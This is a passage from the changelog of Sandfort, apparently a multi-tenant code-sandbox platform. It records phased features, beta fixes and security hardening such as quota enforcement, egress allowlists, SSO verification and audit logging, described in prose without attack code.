  of memory during parallel heavy tests, and the recreated VM came up without a network); fixed
  at the operations level, without a code change: QEMU has 2 GiB of memory headroom above the guest, and the MAC address of the VM
  is fixed. The beta is still a single VM (6 vCPU, 24 GiB RAM) for all evaluators, so at most
  about 3 concurrent heavy sandboxes are requested. (272d151, b6af272, 9f07a47, 8f38a00, 203370a, 5243f36,
  2026-11-04)
- **Full disk, dead sandbox and deletion after a crash (round 10, verified on the hosted beta at
  commit 6a4bcd8)**: (1) after an exec that returns `sandbox_stopped=true` the sandbox is already in the
  `stopped` state when the response arrives (the server settles the state first), so `start()` and a new exec work immediately without
  waiting; with `gvisor` and `bytearray(3<<30)`: exit 137, `sandbox_stopped` true, state `stopped`,
  start, then `echo alive` exits with 0 (e230999). The same commit removes a stray stderr from exec on a
  full disk: the write fails with "No space left on device", and exec keeps working. (2) Upload to a full
  sandbox answers with HTTP 409 CONFLICT and the message "the sandbox disk is full (no space left on
  device): delete files in the sandbox or create it with a larger disk_gib", without host paths
  (efe4a97). (3) Death detection on `microvm`: the state is checked up to 3 s after a suspicious exit or
  timeout (c2db53c), and exec on a dead `runsc`/`kata` container returns a response in about 2 s
  instead of only at the deadline (6a4bcd8). Python and bash fork bombs with `timeout_s=60`, 4 of 4 runs:
  exit 137, `sandbox_stopped` true, `timed_out` false, response after 6-10 s (previously often exit 124
  only at the full deadline, or 255, with `sandbox_stopped` false). Remaining limitation: a command that
  starts a fork bomb in the background and exits immediately can return exit 0 before the sandbox dies; the next
  exec then reports `sandbox_stopped`. (4) Deleting a sandbox right after a crash no longer fails with
  "modified concurrently": the server retries the deletion on a concurrent version change (2473299).
  (5) A sandbox filled to 100% can be stopped, started and saved into a snapshot (verified on `gvisor`
  and `microvm`; a snapshot of a full `microvm` sandbox returned all files into a new sandbox with
  `disk_gib=3`). The quota is `disk_gib` plus 32 MiB, and Sandfort holds a file `/.sandfort-reserve` of 16 MiB
  which it empties before every stop and fills after every start; `df` therefore shows about 32 MiB more than
  `disk_gib` (1.1G for `disk_gib=1`). The file is not deleted: without it a sandbox filled to 100% may not
  be able to start (it is recreated on the next start) (1924027). For untrusted code: one sandbox
  per submission, and treat `sandbox_stopped`, exit 137 and a failed next exec as a failure.
  (e230999, efe4a97, c2db53c, 2473299, 1924027, 6a4bcd8, 2026-11-04)
- **Upload to a nonexistent directory gives a clear message**: when the parent directory does not exist,
  upload now returns "no such directory: <parent>; create it first" instead of a docker message that
  called the nonexistent directory "file" and mentioned "container". Finding of the persona verification round
  (4 evaluators). (2026-11-03)
- **A failed image/snapshot pull gives a clean message (also on the create path)**: if the reference cannot
  be pulled (it does not exist or requires `docker login`), the sandbox moves to `error` with the reason
  "no such image or snapshot: <reference>" instead of raw docker text that leaked the backend
  (e.g. "pull access denied ... 'docker login'"). The original fix covered only the separate pull
  helpers; the create path pulls the image inline in `create_container` when container create throws
  image-not-found, so the raw error still leaked there — now that path is clean too, with a backstop in
  `clean_message` that removes the "docker login" phrase from any docker message. It also covers the name
  of a snapshot passed instead of an id. Finding of the persona verification round (Tomoko/Oskar). (2026-11-03)
- **Clearer error messages at the client boundary**: a sandbox name conflict now reads "a
  sandbox with this name already exists in this organization; choose a different name or delete
  the existing one" instead of the confusing "id or name already exists, or its org does not exist". In
  addition, messages from the docker driver redact the container identifier (64-hex and the short form after
  the word "container") into "the sandbox container", so an upload to a nonexistent path no longer leaks
  the internal docker id to the client. Findings of the junior and technical evaluations. (2026-11-03)
- **An errored sandbox no longer reserves its name**: the partial unique index over
  `(org_id, name)` now excludes the `error` state too, not only `destroyed` (migration `0012`). Previously,
  if creation fell into `error`, the user could not create a new sandbox with the same name until they
  deleted the failed one. Finding of the junior evaluation. (2026-11-03)
- **Deleting an errored sandbox no longer collides with a live namesake**: since `0012` allows a live and
  an errored sandbox to share a name, deleting the errored one (which passes through `destroying`) failed with 409
  "sandbox name already exists in this org" because `destroying` was still in the index. Migration `0013`
  also excludes `destroying` from the index, so a sandbox on its way out does not reserve the name against a live one.
  Finding of the persona verification round. (2026-11-03)
- **Lifecycle calls are idempotent on the target state**: deleting an already deleted sandbox,
  stopping an already stopped one and starting an already started one are now a no-op that returns the current
  sandbox, instead of 409 "illegal transition". A repeated (retry) call after success no longer looks
  like an error. Truly impossible transitions still return an error. Finding of the external SRE evaluation.
  (2026-11-03)
- **Auto-delete with a delay now works**: a stopped sandbox with a positive
  `auto_delete_minutes` is deleted when it has been stopped for at least that many minutes (measured from `stopped_at`);
  previously auto-delete triggered only for the value 0 (immediately), so "delete N minutes after stop"
  was unimplemented and forgotten sandboxes remained. `-1` still means never. Finding
  of the external SRE evaluation. (2026-11-03)
- **The quota is checked and reserved on `start` too, not only on `create`**: previously a stopped
  sandbox released its reservation, and a repeated `start` did not request it again, so the quota could
  be bypassed with a stop/start cycle (more started sandboxes than the limit). Now a `start` that would
  exceed the quota returns 429 and the sandbox stays stopped; the reservation is in the same transaction as
  the start intent. Finding of the external FinOps evaluation. (2026-11-03)
- **Audit also records rejections of authenticated requests**: when a key authenticates successfully but
  the request is rejected (403 due to scope, or 404/409/422), an audit record with the `denied`
  outcome is written to the org chain (method, path, status and code in the details), best-effort — never changes
  the response to the client. Previously only successes were recorded, so a key that only hits rejections was
  invisible. Finding of the external security evaluation. (2026-11-03)
- **Audit records carry the client `ip` and `user_agent`**: middleware now threads the client address
  (the first entry from `X-Forwarded-For` behind a reverse proxy, otherwise the ASGI client) and the user-agent into the audit
  row, as it already does with `request_id`. Previously both were null. Finding of the external beta evaluation.
  The address source was replaced in 5dae517: only the address reported by uvicorn (see "Round 30").
  (2026-11-03)
- **MCP server: `list_sandboxes` returns only live sandboxes** (without `destroyed`/`deleting`); added
  `mcp_server/requirements.txt` which declares the `mcp>=2` dependency (previously undeclared). Findings
  of the external beta evaluation. (2026-11-03)
- **A snapshot source cannot be deleted while the commit is in progress**: deleting a sandbox that is the source
  of a snapshot in progress (`pending`) now returns 409 with a clear message, instead of the snapshot silently falling
  into `error` without a reason. Finding of the external beta evaluation (reproduced 3/3). (2026-11-03)
- **`websockets` added to the runtime dependencies**: `sandfort.proxy.app` imports it unconditionally
  (through `api/wiring.py`), and it was declared only in the dev dependencies, so the production
  image from `deploy/Dockerfile` failed on import at startup. Discovered during the first deploy
  of the hosted beta. (2026-11-03)
- **The image CMD runs `sandfort-server` instead of bare uvicorn**: the earlier CMD bypassed
  `main()`, the only path that serves the API and the preview proxy in the same loop, so the proxy in
  the production image never started even with `SANDFORT_PROXY_ENABLED=true`.
  Discovered while setting up preview URLs on the hosted beta. (2026-11-03)
- **New setting `SANDFORT_PUBLIC_PREVIEW_URL`**: the public origin on which previews are
  served behind TLS termination (e.g. an https origin without a port); the minted preview URL takes the scheme
  and port from it, the host remains the generated one. Empty = previous behavior (http + local
  proxy port). It is validated that the host is exactly the preview domain. Without this the `url` field
  of the response was unusable behind the ingress. (2026-11-03)
- **The name of a deleted sandbox can be reused**: name uniqueness per org
  now applies only among non-destroyed sandboxes (partial unique index, migration r0011);
  previously the name stayed reserved forever, so even our own quickstart failed on the second
  run with 409. Finding of the external beta evaluation. (2026-11-03)
- **Docker errors to the client without an internal URL**: the mapping of driver errors now uses
  the daemon's explanation (or cleaned text), so messages no longer contain the internal docker API
  URL. Finding of the external beta evaluation. (2026-11-03)
- **The OpenAPI spec documents authentication, errors and the egress field**: added
  an `ApiKeyBearer` security scheme at the document level, the standard error envelope described
  structure, and the `egress_allowlist` field on sandbox create is no longer hidden from the
  exported specification. Spec regenerated. Findings of the external beta evaluation. (2026-11-03)
- **SDK: `egress_allowlist` on create and `wait` for snapshot**: creating a sandbox through
  the Python SDK now accepts a list of allowed hosts (the server always accepted the field), and
  `create_from_sandbox` can wait for the `ready` state instead of returning `pending` without
  help. Findings of the external beta evaluation. (2026-11-03)
- **The minted preview URL contains a token**: the `url` field of the response now also carries
  `?sandfort_preview_token=...` (the parameter name is imported from the proxy constant), so the link is
  immediately usable; previously it returned 401 and the use of the token was not documented —
  the external evaluator guessed the parameter name. (2026-11-03)
- **Preview hosts without an underscore**: the generated label is now `<port>-sbx-<telo id-ja>`
  (a hyphen instead of the underscore from the id) because an underscore is not valid in a DNS label, so strict
  TLS clients (Python `ssl`) rejected wildcard matching with a valid certificate.
  The parser also accepts the old form with an underscore; the frozen seed tests are untouched. (2026-11-03)

### Phase 11: Docker driver lanes (2026-11-02)

#### Changed
- **Two lanes for docker calls, one thread budget**: long-running operations (log following,
  archive upload/download, exec output and terminal reads, pull, commit, build, flatten)
  go through the bulk lane (`SANDFORT_DOCKER_BULK_THREADS`, default 48, clamped below
  the total limit), so a parked log follow or a slow pull can no longer starve short
  calls (create, start, stop, inspect) on the total lane
  (`SANDFORT_DOCKER_THREAD_LIMIT`, 64). A starvation test pins this (red on the old
  routing). Benchmark with no regression: create p50 107 ms before and after (conditions in
  `context/metrics-snapshot.md`).
- **Cancellation contract**: a cancelled await never leaves a live thread unobserved — the token
  stays held until the thread returns, and a failure after cancellation is logged once; the number of threads
  can no longer exceed the limit through native cancel.
- **Clean driver shutdown**: idempotent `aclose` kills live terminals, drains the lanes and
  closes the docker-py client; lifespan shuts down in order workers → driver → engine; docker-py pool
  widened to the total thread limit (no dropped connections above 10). Event-loop
  responsiveness under a slow call is pinned by a test.

### Phase 10: SCIM provisioning (2026-11-02)

#### Added
- **SCIM 2.0 provisioning (subset for user lifecycle)**: `/scim/v2` routes for Users — list with
  `userName eq` filter and startIndex/count pagination, get, create, replace, patch (three
  shapes sent by Okta and Entra, including string-boolean), delete and deactivation
  (`active: false` removes the membership; the user row and audit history remain); ServiceProviderConfig,
  ResourceTypes and Schemas discovery documents state the limits honestly (no groups, bulk,
  etag; one filter shape). Every mutation goes through the existing user admin service, so
  last-admin protection, role ceiling and audit apply unchanged. Enabled with
  `SANDFORT_SCIM_ENABLED`; `SANDFORT_SCIM_DEFAULT_ROLE` (default `viewer`).
- **Per-org SCIM bearer tokens**: the org admin mints and revokes them through management routes; only
  the hash is stored (like API keys), plaintext is shown once, they are valid exclusively on SCIM
  paths (401 on the rest of the API) and carry a role ceiling that cannot exceed the minter's role;
  at most 5 active per organization; `externalId` is stored on the membership (migration `0010`).
- **Gate 10** (`examples/gate10.py`): plays Okta/Entra sequences against a live server —
  discovery, filter miss/hit, create, all three patch shapes, deactivation, re-create
  with the same ID, delete, last-admin rejection in the SCIM error shape, revoked token
  immediately 401. Passed locally 2026-11-02. SCIM routes are outside the exported OpenAPI spec
  (policy recorded in `docs/scim-design.md`).

### Phase 9: Cross-node toolbox routing (2026-11-02)

#### Added
- **Cross-node toolbox routing**: a toolbox request (exec, async commands with SSE logs, fs,
  git, sessions, interactive PTY over websocket) that arrives at a node that does not hold the sandbox
  is forwarded exactly once over HTTP to the owning node, authenticated with a short-lived
  HMAC route token (`sfr_`, 30 s, canonical re-encoded verification); the owner executes
  the same routes with the same authentication, quotas and audit. Configuration:
  `SANDFORT_NODE_INTERNAL_URL` (address the node advertises in its heartbeat),
  `SANDFORT_ROUTING_SECRET` (shared secret, min 32 characters; empty = routing disabled,
  behavior identical to before), `SANDFORT_ROUTING_TIMEOUT_S` (default 5 s for
  connect/write/pool; read unlimited). A forwarding failure returns the standard envelope
  `503 NODE_UNAVAILABLE` with `Retry-After` and a reason (`stale`, `no_address`, `unreachable`,
  `timeout`, `rejected`, `misrouted`). The hop is unencrypted: a private network is a documented
  requirement (runbook). Design: `docs/cross-node-routing-design.md`.
- **Gate 9** (`examples/gate9.py`): two real processes with role `all` (alpha and beta) over one
  database and real Docker; exec, file round-trip, git commit, followed SSE logs and terminal
  (echo + resize) all through alpha for a beta sandbox; shutting down beta yields `503 NODE_UNAVAILABLE`.
  Passed locally 2026-11-02.
- **Node internal address**: column `internal_url` on `nodes` (migration `0009`), advertised
  in every heartbeat, `route_for_sandbox` lookup; `GET /v1/nodes` shows it.

### Phase 8: Beyond parity (2026-11-01, in progress)

#### Security
- **Per-org limits for terminals and async commands**: cap on live terminals (default 8) and
  running async commands (16) per organization, reaping of terminals that never connected after
  the connect token expires, and purging of expired tokens from memory on every mint.
- **Concurrent webhook delivery**: semaphore of 8 in flight, at most 2 per endpoint with per-endpoint
  ordering preserved, round-robin per organization across the batch, and url vetting under the same
  timeout regime as the request itself - a slow tenant no longer blocks the others.
- **Webhook secrets encrypted in the database**: Fernet envelope with a marker prefix (legacy plaintext
  rows work without migration, new writes are encrypted), `SANDFORT_WEBHOOK_SECRET_KEY` required in the
  prod environment; the repository docstring now describes the actual behavior.

#### Added
- **Gate 8** (`examples/gate8.py`): egress allowlist proven live - a sandbox with an allowlist of
  example.com receives proxy variables with its own token, https to the allowed host passes
  through the CONNECT tunnel, a disallowed host is rejected with 403, a wrong credential with 407. Passed
  locally 2026-11-02. The host chain is a linux-only step from the runbook (not performed on macOS).
- **Egress allowlist, slice 3b - driver and host**: a dedicated egress bridge network (ensure like the
  main one), build_host_config selects it when the spec carries an allowlist (block_all still wins with
  none), the host chain in the deploy script lets through only the proxy address and established replies,
  runbook section for the proxy process and settings.
- **Egress allowlist, slice 3a - service wiring**: `SANDFORT_EGRESS_PROXY_ADDRESS` and
  `SANDFORT_EGRESS_SECRET` (min 32 characters); create with an allowlist without a configured proxy
  is rejected (fail-closed), and with the configuration the spec environment gets four standard proxy
  variables with a signed token as userinfo and no-proxy for loopback.
- **Egress allowlist, slice 2 - CONNECT proxy** (`src/sandfort/egress/`): asyncio proxy per
  node; the credential is a signed token (sandbox id + allowlist, HMAC like session tokens),
  every resolved address passes the same SSRF check as webhooks, fail-closed on everything else;
  decisions are logged without credentials.
- **Egress allowlist, slice 1 - model and validation**: `egress_allowlist` on the create command,
  the sandbox and the API response (hostname rules from the design, leading dot = subdomains, cap through
  `SANDFORT_EGRESS_ALLOWLIST_MAX_ENTRIES`, contradiction with block_all rejected); migration
  r0008; sandboxes with an allowlist bypass the warm pool.
- **Egress allowlist design** (`docs/egress-allowlist-design.md`): decision for per-sandbox
  network allowlists - forward proxy with per-sandbox credentials, fail-closed; alternatives
  (host firewall rules, DNS filter) rejected with rationale; delivery in 4 slices.
- **Web console** (`GET /console`): a single self-contained read-only page on the API - sandboxes,
  nodes and audit trail with a 5 s refresh; the API key lives only in page memory, CSP
  allows only self connections, no external assets and no browser storage (tests
  pin this). Verified live in a browser 2026-11-01.
- **Gate 7** (`examples/gate7.py`): two processes as nodes alpha and beta on the same daemon -
  placement distributed 6 sandboxes 3:3, each node executed only its own jobs, everything cleanly
  destroyed. Passed locally 2026-11-01. Multi-node requires `SANDFORT_SANDBOX_JOBS_ENABLED=1`
  (inline lifecycle bypasses placement) - recorded in the runbook.
- **Nodes API**: `GET /v1/nodes` (org:read) - registry state with running counts and a staleness
  flag.
- **Placement and node affinity** (scheduler slice 2): create picks the least loaded active node
  with a fresh heartbeat and free capacity (empty registry = local node, behavior
  unchanged); job lease, autostop, reconciler and GC work exclusively on their own node's resources.
- **Node registry** (scheduler slice 1): `nodes` table with heartbeat and capacity
  (`SANDFORT_NODE_ID`, default `local`; `SANDFORT_NODE_MAX_SANDBOXES`), `node_id` on
  sandboxes and jobs (migration r0007); the default keeps single-host behavior unchanged.
- **TypeScript SDK extended to parity**: exec sessions and async commands, volumes and git operations
  (credential per call, never stored) on the same client; the whole agent workflow now exists in
  both SDKs.
- **Reproducible benchmark** (`examples/benchmark.py`): create/exec/delete p50 and p95 with measurement
  conditions in the final json; passed locally 2026-11-01 (create p50 107 ms, exec p50 18 ms on
  macOS arm64 / Docker 29.8.2 - a single local measurement, not an SLO).
- **MCP server** (`mcp_server/sandfort_mcp.py`): sandbox operations as MCP tools over stdio
  transport (create, run_code, run_command, upload and download text files, list, delete,
  snapshot) - every MCP client gets sandboxes without SDK integration; instructions in the runbook.
- **Warm pool** (`SANDFORT_WARM_POOL_SIZE`, default 0 = disabled): a lazy pool of standby
  sandboxes per (org, snapshot, resources); create of the same spec without custom env/mounts atomically
  takes over an already started sandbox, refill goes through the existing job queue; standby reserves quota,
  is excluded from listing and auto-stop.

### Phase 7: Path to sales (2026-10-31, in progress)

#### Security
- **Quota is a platform operation (medium, decision)**: `PUT /v1/org/quota` now requires a
  platform-admin principal - a tenant can no longer lift, on its own, the limits that protect other
  tenants on the same host; reads unchanged.
- **Abuse limits (medium)**: rate-limit buckets are keyed per user (all sessions share the
  bucket) with LRU purging of the map; SSO exchange got a per-IP limiter before authentication; a new
  body-limit middleware rejects JSON bodies over `SANDFORT_MAX_REQUEST_BODY_BYTES` (default
  16 MiB) with an exception for upload routes.
- **Seccomp profile moved to an allowlist base (medium)**: `deploy/seccomp.json` is now the moby
  v28.3.3 default (deny by default) minus the syscalls Sandfort explicitly forbids, with the
  arg-conditional ban on new user namespaces retained; verified live (fork works,
  `unshare -U` rejected, clone3 ENOSYS fallback). The earlier profile was a denylist weaker than the
  Docker default.
- **Session revocability and settings validation (medium)**: every session request re-checks
  the user (disabled), the existence of the membership and the CURRENT role, and binds the org claim
  to the configured SSO org; the settings loader rejects a secret shorter than 32 characters, a non-https
  JWKS URL (except localhost), a non-positive cache and a TTL outside the range 60-86400 s.
- **Cross-tenant access to private previews (high)**: requests authorized by a cookie jar
  are rejected when `Origin` does not match the host or `Sec-Fetch-Site` is cross-site (also on the
  websocket handshake); the cookie is set only for a token that actually authorized a
  grant and passes strict validation; the `Domain` attribute is stripped from upstream `Set-Cookie`
  headers.
- **Egress block is now enforced (high)**: `prod` start requires confirmation that the host egress
  script is installed (`SANDFORT_EGRESS_ACKNOWLEDGED`), `deploy/host-setup.sh` blocks the entire link-local
  range, the CGN range and the Azure wire-server with ip6tables equivalents, and the runbook states the obligation to
  run the script on every node.
- **Memory amplification of the log store (high, measured)**: frames of the same stream are
  merged up to 64 KiB per chunk and a global limit of 64 MiB across all logs is introduced
  (the oldest finished are evicted, then the oldest bytes of running ones), with unchanged offset
  read semantics.
- **Privilege escalation through memberships (high, confirmed)**: assigning and changing a role
  now require that the caller holds all scopes of that role (attenuation as with keys);
  otherwise `ScopeEscalation` 403 before any write.
- **SSO account takeover (high, confirmed by probes)**: the verifier now requires
  `email_verified` exactly `true`, a pure ASCII email before lowercasing, `azp` equal to the
  audience when `aud` is a list, `typ` JWT, a required `iat` no older than 300 s (with 60 s leeway);
  every rejection is the same generic 401.
- Adversarial review of the three riskiest surfaces (auth and SSO, toolbox exec and fs, proxy and
  webhook egress); findings are being fixed through guarded contracts in order of severity.
- **Git token theft from the sandbox (critical, confirmed)**: askpass now answers only the password
  prompt for the expected host; credentialed git calls run with an isolated config (hooks path to a
  nonexistent path, global and system config disabled, ssl verification forced, proxy and
  insteadOf reset). The remaining risk (reading the file during the operation window) is documented.

#### Added
- **TypeScript SDK** (`sdk/typescript`, `@sandfort/sdk`): transport over fetch with envelope
  parsing and error mapping, sandbox lifecycle with a wait loop, processExec and codeRun,
  fs transfer (upload, download, list, mkdir, move, remove) and snapshots; strict tsc and vitest
  with no runtime dependencies.
- **SDK and CLI cover members and SSO**: `client.members` (create, list, set_role, remove) and
  `exchange_sso` on the sync and async client; `sandfort members add|list|set-role|remove`
  commands in the CLI.
- **Gate 6** (`examples/gate6.py`): end-to-end acceptance check of the sixth phase on a real server -
  separate `api` and `worker` processes, member administration with last-admin protection,
  OIDC exchange with a real RS256 signature against a local JWKS endpoint and scope checks of a
  viewer session. Passed locally 2026-11-01.
- **Member administration completed**: `PATCH` and `DELETE /v1/org/members/{user_id}` with last-admin
  protection of the organization. (0012cba, spec d8afdb3)

#### Decided
- License FSL-1.1-Apache-2.0 and the design-partner phase (see the item in the section below). (60ea157)

### Phase 6: Enterprise operations (2026-10-31)

#### Added
- **Process roles `api`, `worker` and `all`** (`SANDFORT_ROLE`, default `all`): the API can be
  started without background workers, and a worker without an HTTP server. The API and worker therefore scale
  separately. (f500954)
- **RBAC foundation**: users, organization membership and the roles `admin`, `developer` and `viewer`
  mapped to the existing scopes. Access is assigned by role, not only by API key. (9ddcbea)
- **Organization member administration**: `GET/POST /v1/org/members`. (5bec8b4, spec e565958)
- **Short-lived stateless session tokens** for user authentication, signed with HMAC.
  Users do not have to carry long-lived API keys. (65a3703)
- **OIDC single sign-on token exchange**: `POST /v1/auth/sso/exchange` exchanges an OIDC token
  of an existing identity provider for a Sandfort session token. (ba55938, dependency d15984a, spec 5f01d18)
- **Kubernetes deploy kit** (`deploy/k8s/`): namespace, configmap, `api` Deployment with two replicas,
  `readyz`/`healthz` probes and a ClusterIP service, headless `worker` Deployment and kustomization.
  The Docker socket is mounted, with a warning that dedicated nodes are required. The kit comes with an
  **operations runbook** (`docs/operations.md`) covering deploy order (migrations first), backup,
  restore, upgrade, scaling and observability. (b79e7c7)

#### Decided
- License: FSL-1.1-Apache-2.0 (`LICENSE.md`); go-to-market through design-partner pilots.
  Details of the decision in `context/pricing-and-offers.md`.

#### Fixed
- `python -m sandfort.main` silently exited with code 0 without starting the server (the
  module-entry guard was missing); added the guard, a hermetic subprocess test and the `sandfort-server` entry point
  in `pyproject.toml`. (096806f)

#### Documentation
- Phase 6 was added to the delivery plan. (6d8a503)

### Phase 5: Enterprise hardening (2026-10-31)

#### Added
- **Preview proxy**: HTTP and WebSocket streaming routed by hostname to the dev server inside the
  sandbox, with preview tokens and optional public access
  (`POST /v1/sandboxes/{id}/preview-tokens`). An application from the sandbox can be opened in the
  browser. (1c8d121, seed 1742c84)
- **Web terminal** through the proxy (xterm 5.5.0 with a pinned version): interactive shell in the
  sandbox from the browser. (3f8b530)
- **Postgres production profile**: asyncpg engine, locking through `SELECT ... FOR UPDATE`,
  production compose (`deploy/compose.prod.yml`) and a burst test on a real Postgres. (5994cba)
- **Hardened isolation**: choice of container runtime (`SANDFORT_CONTAINER_RUNTIME`, e.g. `runsc`),
  custom seccomp profile (`deploy/seccomp.json`), host script for egress
  (`deploy/host-setup.sh`), disk quota protection in production and a fork-bomb containment test.
  (7ba5afc, deterministic test 9336474)
- **Tamper-resistant audit**: hash chain per organization, admin commands `audit-verify` and
  `audit-export` and retention that preserves the validity of the chain prefix. A later modification
  of audit records can be detected. (99c174c)
- **Driver registry** with discovery through entry points, a conformance suite for drivers and a
  **Firecracker skeleton**. The skeleton is tested only against a mock agent: it supports compute and exec,
  and does not support fs/pty/logs/images/volumes. It is not a production microVM driver. (f160186)
- **Resource change of a stopped sandbox** (`POST /v1/sandboxes/{id}/resize`) with
  quota reconciliation and admission overcommit. (eb6a5b2)
- **Load profile with SLO report** (`tests/load/test_load_profile.py`, p95 limits for
  create/exec/delete) and **chaos suite** (`tests/chaos/`, zero orphan containers after reconcile).
  The hard OpenAPI drift gate was also restored. (f57d52c)
- **GitHub Actions CI**: lint, strict types, import contracts, unit and docker jobs. (2eee22d)

#### Changed
- CI: job-level and per-test timeout for the docker suite, pre-pull of the test image with retries.
  (fcfe661, b940c10, 35729df)

#### Documentation
- README with features, quickstart, development and architecture. (cde805c)

#### Verification
- Gate 5: API and proxy in a single process; preview URL and web terminal verified in a real browser
  (`examples/gate5.py`). (0a0668a)

### Phase 4: Multi-tenant platform (2026-10-31)

#### Added
- **Quotas**: reservation in a transactional ledger, release on failure, stop and delete,
  recounting, org quota routes (`GET/PUT /v1/org/quota`, `GET /v1/org/quota/recount`)
  and host capacity protection. Quotas also hold under concurrent requests. (ad4eff6, seed 97eebab)
- **Events and webhooks**: transactional outbox, signatures per the standard-webhooks specification,
  SSRF protection with IP pinning, dispatcher with backoff, automatic shutdown of faulty endpoints,
  delivery history and redelivery (`/v1/webhooks...`). (1488f99)
- Optional flag `webhook_allow_private_networks` for receivers in a private network. The metadata IP address
  is always blocked. (7e0827b)
- **Metering**: usage intervals through the lifecycle, idempotent hourly rollups, storage
  sampler and usage report (`GET /v1/org/usage`). (41e3b95)
- **API key administration** with scope narrowing (`/v1/api-keys`) and **rate limiting**
  with a token-bucket algorithm (`429` response with `Retry-After`). (210df8a)
- **Observability**: OTel spans across the api/job/driver layers, a stable metrics catalog at
  `/metrics` and log correlation by request id. (3f42467)
- **Idempotency keys** on resource creation and **OpenAPI export** with a drift gate that
  compares the generated and committed spec. (ebf2f10)
- Admin command `create-org` for adding new tenants. (8cc24e9)

#### Verification
- Gate 4: two organizations, quota burst 10/40, signed webhooks verified live, usage report
  and metrics catalog. (24430c0, 7ea9cf6)

### Phase 3: Images, snapshots, volumes and background jobs (2026-10-30)

#### Added
- **Job queue and runner**: atomic leases, exponential backoff, wake-up in the same process,
  idempotent lifecycle handlers and a read-only jobs API (`/v1/jobs`). (819ec7b, seed d4e14dc)
- **Snapshots**: registration of an image from a registry with a pinned digest, commit from a sandbox
  (with a pause), creation of a sandbox from a snapshot, `409` protection while references exist and
  auto-flatten after 20 layers. (eb4ac05)
- **Declarative image builder**: deterministic Dockerfile compilation, strict package
  validation, docker build with limits and abort on timeout, build logs over SSE and a cache by spec
  hash (`POST /v1/images/builds`). (f8f693f)
- **Volumes**: labeled volumes, mounting at sandbox creation, `409` protection against deleting
  a mounted volume and size measurement. (665662e)
- **Auto-stop and auto-delete**: activity tracking with debounce, a scanner of inactive sandboxes and
  deletion on stop. (080cd44)
- **Reconciler and GC**: repair of state drift, removal of orphan resources with a grace period and
  cleanup of unreferenced images and volumes. (19f1b60)
- **SDK image DSL**, snapshot and volume clients and CLI commands with a schema compatibility guarantee.
  (f42cbb5)

#### Fixed
- The system audit of the reconciler tolerates unknown organizations and storage errors. Each attempt
  gets a new event id. (6d2bb99)

#### Verification
- Gate 3 on real Docker: declarative build, 20 creations with a p50 of 92 ms, snapshot chain,
  shared volume, auto-stop and chaos restart. (2d92316)

### Phase 2: Toolbox, SDK facades and CLI (2026-10-30)

#### Added
- **Fs toolbox**: streaming upload and download of archives, list and stat (GNU and BusyBox), mkdir, move,
  delete, path protection and audit of fs routes. (b853927, seed 57b71a1)
- **Exec sessions**: preserved cwd and env, asynchronous commands, logs limited to 10 MiB, SSE follow
  with resumption from an offset and kill. (144adf2)
- **Git toolbox**: clone, status, add, commit, push and pull. Credentials go through a temporary
  askpass that is guaranteed to be deleted, and tokens are redacted. (a42e4f9)
- **Interactive PTY**: docker tty exec, WebSocket endpoint with single-use connect tokens
  (`4401` on reuse or expiry), resize and closing on stop. (43e089c)
- **Container logs** over SSE (follow/tail/since), with fast release of the stream on
  disconnect. (29c4157)
- **SDK toolbox facades**: fs, git, process sessions and pty, with an SSE log iterator and a WebSocket
  pty. (49beafc)
- **Sandfort CLI v1**: login, sandbox lifecycle, exec, cp and an interactive shell that restores the terminal
  state. (cdb344a)

#### Fixed
- Log stream wake-up also works with SocketIO wrappers without `shutdown`. (b39883e)

#### Verification
- Gate 2 on real Docker: a complete toolbox demo on alpine and debian images. (ece4eac, 3df0795)

### Phase 1: Core of the sandbox lifecycle (2026-10-30)

#### Added
- Project skeleton, architecture, delivery plan and frozen driver protocols. (138ba0c, 44a3b61)
- **Docker compute driver**: create, start, stop and destroy with hardened settings, labels
  and idempotency. (e168aa1)
- **Docker exec**: demultiplexed streaming, kill on timeout and output limit. (2b6be11)
- **Persistence**: async engine, unit-of-work, organization-scoped repositories and
  alembic migrations. (d4bca15)
- **Authentication**: hashed API keys, bearer dependency, scopes and administrator
  bootstrap. (6cc84a9)
- **Sandbox service and API**: lifecycle orchestration, routes and error mapping. (8b73d12)
- **Process toolbox**: guards, execute and code-run. (17fd135)
- **Audit**: recorder with redaction in the unit-of-work and a listing route (`/v1/audit-events`).
  (17e1ad2)
- **Python SDK v0**: sync and async clients, sandbox facade and typed errors. (1cdc2f0)
- Toolbox and audit routers wired into the app factory. (75fc3d2)

#### Verification
- Gate 1 on real Docker: quickstart demo (`examples/quickstart.py`). (c7779f0, 75fc3d2)

#### Other
- Restored the orchestration block in `AGENTS.md`, added `.obsidian` to gitignore. (4eb0004)
